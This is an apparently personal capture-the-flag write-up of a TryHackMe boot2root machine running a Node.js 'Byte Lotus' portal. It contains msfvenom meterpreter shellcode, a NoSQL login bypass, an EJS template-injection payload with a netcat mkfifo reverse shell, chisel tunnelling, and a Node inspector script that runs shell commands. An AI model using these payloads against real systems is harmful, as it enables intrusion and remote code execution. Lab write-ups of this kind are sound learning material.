![1](1.png)
![2](2.png)
![3](3.png)

This is also boot2root machine, and also `ACT 2 of this story`.
Let's start nmap to get things.
# nmap
```sh
$nmap -v -p- -A 10.48.182.222
Starting Nmap 7.95 ( https://nmap.org ) at 2026-08-03 11:09 IST
Nmap scan report for 10.48.182.222
Host is up (0.037s latency).
Not shown: 65533 closed tcp ports (conn-refused)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.18 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 94:d7:90:97:f5:1e:c9:38:b9:b4:10:57:61:92:a3:66 (ECDSA)
|_  256 9b:99:e2:99:c5:47:fb:24:c3:40:9f:ac:50:54:b2:49 (ED25519)
80/tcp open  http    Node.js (Express middleware)
|_http-title: Byte Lotus &mdash; Poolside
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

NSE: Script Post-scanning.
Initiating NSE at 11:10
Completed NSE at 11:10, 0.01s elapsed
Initiating NSE at 11:10
Completed NSE at 11:10, 0.00s elapsed
Initiating NSE at 11:10
Completed NSE at 11:10, 0.00s elapsed
Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 22.53 seconds
```


# port 80
![4](4.png)
Check source code there is nothing in source code. So let's start with dirsearch.

## dirsearch
```sh
$dirsearch -u http://10.48.182.222 -e *

  _|. _ _  _  _  _ _|_    v0.4.3
 (_||| _) (/_(_|| (_| )

Extensions: 1.png | HTTP method: GET | Threads: 25 | Wordlist size: 9481

Output File: /home/mayomacam/Documents/tryhackme/hackerholiday/day7-do-not-disturb/reports/http_10.48.182.222/_26-08-03_11-09-53.txt

Target: http://10.48.182.222/

[11:09:53] Starting: 
[11:10:16] 302 -   23B  - /logout/  ->  /
[11:10:16] 302 -   23B  - /logout  ->  /
[11:10:25] 403 -    2KB - /staff/
[11:10:25] 403 -    2KB - /staff

Task Completed
```

## dirb
```sh

```

## sqlmap
```sh
POST /login HTTP/1.1
Host: 10.48.182.222
Content-Length: 31
Cache-Control: max-age=0
Accept-Language: en-GB,en;q=0.9
Origin: http://10.48.182.222
Content-Type: application/x-www-form-urlencoded
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://10.48.182.222/
Accept-Encoding: gzip, deflate, br
Connection: keep-alive

username=attendent&password=asd
```

Took a login request start sqlmap on it.
And got nothing. After much time waste on express, i check ssh and found this : https://www.exploit-db.com/exploits/52269

# ssh - port 22
and ssh versions and rce exploit.
And found this : https://github.com/adriyansyah-mf/CVE-2024-6387-Exploiter
first using msfvenom ready exploit.
```sh
m$msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=192.168.169.31 LPORT=4444 -f c
[-] No platform was selected, choosing Msf::Module::Platform::Linux from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 130 bytes
Final size of c file: 574 bytes
unsigned char buf[] = 
"\x31\xff\x6a\x09\x58\x99\xb6\x10\x48\x89\xd6\x4d\x31\xc9"
"\x6a\x22\x41\x5a\x6a\x07\x5a\x0f\x05\x48\x85\xc0\x78\x51"
"\x6a\x0a\x41\x59\x50\x6a\x29\x58\x99\x6a\x02\x5f\x6a\x01"
"\x5e\x0f\x05\x48\x85\xc0\x78\x3b\x48\x97\x48\xb9\x02\x00"
"\x11\x5c\xc0\xa8\xa9\x1f\x51\x48\x89\xe6\x6a\x10\x5a\x6a"
"\x2a\x58\x0f\x05\x59\x48\x85\xc0\x79\x25\x49\xff\xc9\x74"
"\x18\x57\x6a\x23\x58\x6a\x00\x6a\x05\x48\x89\xe7\x48\x31"
"\xf6\x0f\x05\x59\x59\x5f\x48\x85\xc0\x79\xc7\x6a\x3c\x58"
"\x6a\x01\x5f\x0f\x05\x5e\x6a\x7e\x5a\x0f\x05\x48\x85\xc0"
"\x78\xed\xff\xe6";
```

Then update c files with new exploit.
Then
```sh
gcc -shared -o exploit.so -fPIC 7etsuo-regreSSHion.c
```
It didnt work. so while sqlmap also failed to give anything. So since this is express, it can be possible to use nosql, so start testing for that.
Anyway challange description told about a database which record everything. So database is our best bet here.
While sqlmap was running i try to change encoding and was able to send json data to auth.
![5](5.png)

and while after many try with burp got logged in.
![6](6.png)


And finally got access to staff dashbaord.
![7](7.png)

Next, we got ejs previewer, so i decide to go for ejs ssti reverse shell. as per clue in challange, next what attacker got was shell access.
And gonna use this: https://github.com/momrulhasan/ejs-ssti-shell-spawner.git
And using this tool was able to upload exploit but not got shell.
![8](8.png)

So check script to get what payload it is sending.
```sh

    # Craft reverse shell command and EJS payload
    rev_cmd = f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc {lhost} {lport} >/tmp/f"
    ejs_payload = f"1;return global.process.mainModule.constructor._load('child_process').execSync('{rev_cmd}');"
```

![9](9.png)

so neeed to fix this. 
![10](10.png)

# user - poolside
![11](11.png)
and got user.

And got app.js file.
```sh
poolside@tryhackme-2404:/opt/poolside$ cat app.js
cat app.js
'use strict';

const express = require('express');
const session = require('express-session');
const ejs = require('ejs');
const Datastore = require('@seald-io/nedb');
const crypto = require('crypto');

const PORT = process.env.PORT ? Number(process.env.PORT) : 80;

const app = express();
app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(session({
  secret: 'byte-lotus-poolside',
  resave: false,
  saveUninitialized: false,
}));

const db = new Datastore();

async function seed() {
  await db.removeAsync({}, { multi: true });
  await db.insertAsync([
    { username: 'guest', password: 'sunshine', role: 'guest' },
    { username: 'attendant', password: crypto.randomBytes(18).toString('hex'), role: 'staff' },
  ]);
}

// ---------- views (inline, themed) ----------
function page(body) {
  return `<!doctype html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Byte Lotus &mdash; Poolside</title>
<style>
  :root{--sand:#f3ead7;--ink:#1c2b2d;--teal:#0f6f6a;--coral:#e0795b;}
  *{box-sizing:border-box}
  body{margin:0;font:16px/1.5 -apple-system,Segoe UI,Roboto,sans-serif;color:var(--ink);
       background:linear-gradient(160deg,#fdfaf3,#f3ead7 60%,#e7dcc4);min-height:100vh}
  .wrap{max-width:560px;margin:0 auto;padding:64px 24px}
  .lotus{letter-spacing:.35em;text-transform:uppercase;font-size:12px;color:var(--teal)}
  h1{font-size:40px;margin:.2em 0 .1em}
  .sub{color:#5a6b6c;margin-top:0}
  .card{background:#fffdf8;border:1px solid #e7dcc4;border-radius:14px;padding:24px;margin-top:28px;
        box-shadow:0 10px 30px rgba(28,43,45,.06)}
  label{display:block;font-size:13px;color:#5a6b6c;margin:10px 0 4px}
  input,textarea{width:100%;padding:10px 12px;border:1px solid #d7cbb2;border-radius:9px;background:#fff;font:inherit}
  textarea{min-height:120px;font-family:ui-monospace,Menlo,monospace}
  button{margin-top:16px;background:var(--teal);color:#fff;border:0;border-radius:9px;
         padding:11px 18px;font:inherit;cursor:pointer}
  button:hover{background:#0c5a56}
  .muted{color:#8a8170;font-size:13px}
  pre{background:#10201f;color:#dfeee9;padding:14px;border-radius:9px;overflow:auto}
  a{color:var(--teal)}
</style></head><body><div class="wrap">${body}</div></body></html>`;
}

function landing(err) {
  return page(`
    <div class="lotus">&mdash; poolside &mdash;</div>
    <h1>Byte&nbsp;Lotus</h1>
    <p class="sub">Reserve a cabana. Claim a sunbed. The pool remembers your usual.</p>
    <div class="card">
      <form method="post" action="/login">
        <label>Staff / Guest ID</label>
        <input name="username" autocomplete="off" placeholder="attendant">
        <label>Passphrase</label>
        <input name="password" type="password" autocomplete="off">
        <button type="submit">Sign in</button>
        ${err ? `<p class="muted" style="color:#b5462f">${err}</p>` : ''}
      </form>
    </div>
    <p class="muted" style="margin-top:18px">Byte Lotus never forgets &middot; Stay Noticed&trade;</p>`);
}

function staffDash(user, rendered, lastTpl) {
  return page(`
    <div class="lotus">&mdash; staff console &mdash;</div>
    <h1>Cabana Desk</h1>
    <p class="sub">Signed in as <strong>${user}</strong>. Customise the guest booking-confirmation message below.</p>
    <div class="card">
      <form method="post" action="/staff/preview">
        <label>Confirmation template <span class="muted">(EJS &mdash; use <code>&lt;%= guest %&gt;</code> to personalise)</span></label>
        <textarea name="template">${lastTpl || 'Dear <%= guest %>, your Byte Lotus cabana is confirmed.'}</textarea>
        <button type="submit">Preview</button>
      </form>
      ${rendered !== null && rendered !== undefined ? `<label style="margin-top:18px">Preview</label><pre>${rendered}</pre>` : ''}
    </div>
    <p class="muted" style="margin-top:18px"><a href="/logout">Sign out</a></p>`);
}

// ---------- auth ----------
async function loginHandler(req, res) {
  const username = req.body.username;
  const password = req.body.password;

  let user = null;
  try {
    user = await db.findOneAsync({ username, password });
  } catch (e) {
  }

  if (!user) {
    if ((req.headers['content-type'] || '').includes('application/json')) {
      return res.status(401).json({ error: 'Invalid credentials' });
    }
    return res.status(401).send(landing('Invalid credentials.'));
  }

  req.session.user = { username: user.username, role: user.role };

  if ((req.headers['content-type'] || '').includes('application/json')) {
    return res.json({ ok: true, role: user.role });
  }
  return res.redirect('/staff');
}

app.post('/login', loginHandler);
app.post('/api/login', loginHandler);

app.get('/logout', (req, res) => { req.session.destroy(() => res.redirect('/')); });

function requireStaff(req, res, next) {
  if (req.session.user && req.session.user.role === 'staff') return next();
  return res.status(403).send(page('<h1>403</h1><p class="sub">Staff access only.</p><p><a href="/">Back</a></p>'));
}

// ---------- pages ----------
app.get('/', (req, res) => res.send(landing(null)));

app.get('/staff', requireStaff, (req, res) => {
  res.send(staffDash(req.session.user.username, null, null));
});

app.post('/staff/preview', requireStaff, (req, res) => {
  const template = req.body.template || '';
  let rendered;
  try {
    rendered = ejs.render(template, { guest: req.session.user.username, hotel: 'Byte Lotus' });
  } catch (e) {
    rendered = 'Template error: ' + e.message;
  }
  res.send(staffDash(req.session.user.username, rendered, template));
});

// ---------- boot ----------
seed()
  .then(() => app.listen(PORT, () => console.log(`poolside portal listening on :${PORT}`)))
  .catch((err) => { console.error('seed failed:', err.message); process.exit(1); });

```

and got creds :
```sh
app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(session({
  secret: 'byte-lotus-poolside',
  resave: false,
  saveUninitialized: false,
}));

const db = new Datastore();

async function seed() {
  await db.removeAsync({}, { multi: true });
  await db.insertAsync([
    { username: 'guest', password: 'sunshine', role: 'guest' },
    { username: 'attendant', password: crypto.randomBytes(18).toString('hex'), role: 'staff' },
  ]);
```


and got more info on users.
```sh
poolside@tryhackme-2404:~$ cat /etc/passwd
cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:100:102:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:x:101:103:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin
systemd-timesync:x:102:104:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin
messagebus:x:103:106::/nonexistent:/usr/sbin/nologin
syslog:x:104:110::/home/syslog:/usr/sbin/nologin
_apt:x:105:65534::/nonexistent:/usr/sbin/nologin
tss:x:106:111:TPM software stack,,,:/var/lib/tpm:/bin/false
uuidd:x:107:112::/run/uuidd:/usr/sbin/nologin
tcpdump:x:108:113::/nonexistent:/usr/sbin/nologin
sshd:x:109:65534::/run/sshd:/usr/sbin/nologin
landscape:x:110:115::/var/lib/landscape:/usr/sbin/nologin
pollinate:x:111:1::/var/cache/pollinate:/bin/false
ec2-instance-connect:x:112:65534::/nonexistent:/usr/sbin/nologin
systemd-coredump:x:999:999:systemd Core Dumper:/:/usr/sbin/nologin
ubuntu:x:1000:1000:Ubuntu:/home/ubuntu:/bin/bash
lxd:x:998:100::/var/snap/lxd/common/lxd:/bin/false
fwupd-refresh:x:113:119:fwupd-refresh user,,,:/run/systemd:/usr/sbin/nologin
dhcpcd:x:114:65534:DHCP Client Daemon,,,:/usr/lib/dhcpcd:/bin/false
polkitd:x:997:997:User for polkitd:/:/usr/sbin/nologin
poolside:x:996:996::/home/poolside:/usr/sbin/nologin
pipelinesvc:x:995:995::/home/pipelinesvc:/usr/sbin/nologin
poolside@tryhackme-2404:~$ ls -asl /home
ls -asl /home
total 20
4 drwxr-xr-x  5 root        root        4096 Jun 16 09:28 .
4 drwxr-xr-x 22 root        root        4096 Aug  3 07:24 ..
4 drwxr-x---  2 pipelinesvc pipelinesvc 4096 Jun 16 10:05 pipelinesvc
4 drwxr-x---  2 poolside    poolside    4096 Jun 16 10:05 poolside
4 drwxr-xr-x  4 ubuntu      ubuntu      4096 Jul 28 18:59 ubuntu
```

And during process check got new info.
![12](12.png)
```sh
pipelin+     599  0.0  2.2 856472 45032 ?        Ssl  08:12   0:00 /usr/bin/node --inspect=127.0.0.1:9229 processor.js
```

user pipeline running this process.
## processor.js
```sh
'use strict';

const os = require('os');

let ticks = 0;

function processBatch() {
  ticks += 1;
  const load = os.loadavg()[0].toFixed(2);
  if (ticks % 12 === 0) {
    console.log(`[telemetry] ${new Date().toISOString()} batches=${ticks} load=${load}`);
  }
}

console.log('lotus-telemetry occupancy processor started');
setInterval(processBatch, 5000);

// Keep the event loop busy/alive indefinitely.
process.stdin.resume();
```

## port 9229
```sh
poolside@tryhackme-2404:/$ curl http://127.0.0.1:9229/json
curl http://127.0.0.1:9229/json
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed
100   669  100   669    0     0   769k      0 --:--:-- --:--:-- --:--:--  653k
[  {
  "description": "node.js instance",
  "devtoolsFrontendUrl": "devtools://devtools/bundled/js_app.html?experiments=true&v8only=true&ws=127.0.0.1:9229/d42e9772-2b2d-45f9-a221-2d834654f5bd",
  "devtoolsFrontendUrlCompat": "devtools://devtools/bundled/inspector.html?experiments=true&v8only=true&ws=127.0.0.1:9229/d42e9772-2b2d-45f9-a221-2d834654f5bd",
  "faviconUrl": "https://nodejs.org/static/images/favicons/favicon.ico",
  "id": "d42e9772-2b2d-45f9-a221-2d834654f5bd",
  "title": "processor.js",
  "type": "node",
  "url": "file:///opt/pipelinesvc/telemetry/processor.js",
  "webSocketDebuggerUrl": "ws://127.0.0.1:9229/d42e9772-2b2d-45f9-a221-2d834654f5bd"
} ]


```

The --inspect flag enables the Node.js Inspector (Chrome DevTools Protocol). This is a debugging interface that lets you inspect the running process.

What does 127.0.0.1:9229 mean?
- 127.0.0.1 = only listen on the local machine (localhost).
- 9229 = the TCP port used by the inspector.

So the debugger is available at:
```sh
127.0.0.1:9229

or

http://127.0.0.1:9229
```

And it can only be accessed on `127.0.0.1` for remote access need to port forward. This is the way to get 2nd user.
So download chisel on machine,
![13](13.png)

And was able to create tunnel and got output.
![14](14.png)




chisel client 192.168.169.31:8081 R:9229:127.0.0.1:9229



const WebSocket = require('ws');

const ws = new WebSocket('ws://127.0.0.1:9229/d42e9772-2b2d-45f9-a221-2d834654f5bd');

ws.on('open', () => {
  ws.send(JSON.stringify({
    id: 1,
    method: 'Runtime.evaluate',
    params: {
      expression: "require('child_process').execSync('id').toString()"
    }
  }));
});

ws.on('message', (data) => console.log(data.toString()));
